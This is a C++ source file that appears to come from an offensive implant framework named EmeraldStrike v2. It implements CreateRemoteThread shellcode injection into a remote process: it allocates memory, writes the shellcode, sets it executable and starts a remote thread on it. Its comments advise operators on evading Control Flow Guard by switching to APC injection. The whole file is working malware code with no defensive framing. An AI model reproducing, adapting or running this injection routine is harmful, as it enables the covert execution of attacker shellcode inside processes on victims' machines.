// EmeraldStrike v2 — CreateRemoteThread (CRT) injection technique
// (src/evasion/injection_crt.cc). Ported verbatim-in-spirit from the v1
// engine (docs/specs-v2/v1-reference/src/evasion/injection_crt.cc), minus
// the build-time INJECTION_TECHNIQUE gate (v2 compiles both techniques;
// shinject picks per task).
//
// CFG caveat — DOCUMENTED, NOT FIXED (the operator picks the technique):
// this technique passes the shellcode address directly as the remote
// thread's start routine. On CFG-enabled hosts that start address is not a
// valid indirect-call target and the thread fails fast with 0xC0000409
// (GUARD_ICALL). Use technique "apc" (Early Bird QueueUserAPC) on modern
// targets; "crt" is kept for legacy/no-CFG boxes.
//
// All remote-process access goes through inst->Win32 resolved pointers only.

#include "evasion/injection.h"
#include "common.h"
#include "config.h"

HANDLE inject_crt(PINSTANCE inst, HANDLE hProcess, BYTE* shellcode, DWORD sc_len, DWORD* step) {
    DBG(inst, "[INJECT] VirtualAllocEx");
    if (step) *step = 21;
    LPVOID remote = inst->Win32.VirtualAllocEx(
        hProcess, NULL, sc_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) { DBG(inst, "[INJECT] VirtualAllocEx FAILED"); return NULL; }

    DBG(inst, "[INJECT] WriteProcessMemory");
    if (step) *step = 22;
    SIZE_T written = 0;
    if (!inst->Win32.WriteProcessMemory(hProcess, remote, shellcode, sc_len, &written)) {
        DBG(inst, "[INJECT] WriteProcessMemory FAILED");
    }

    DBG(inst, "[INJECT] VirtualProtectEx");
    if (step) *step = 23;
    DWORD old_protect = 0;
    inst->Win32.VirtualProtectEx(
        hProcess, remote, sc_len, PAGE_EXECUTE_READWRITE, &old_protect);

    DBG(inst, "[INJECT] CreateRemoteThread");
    if (step) *step = 24;
    return inst->Win32.CreateRemoteThread(
        hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
}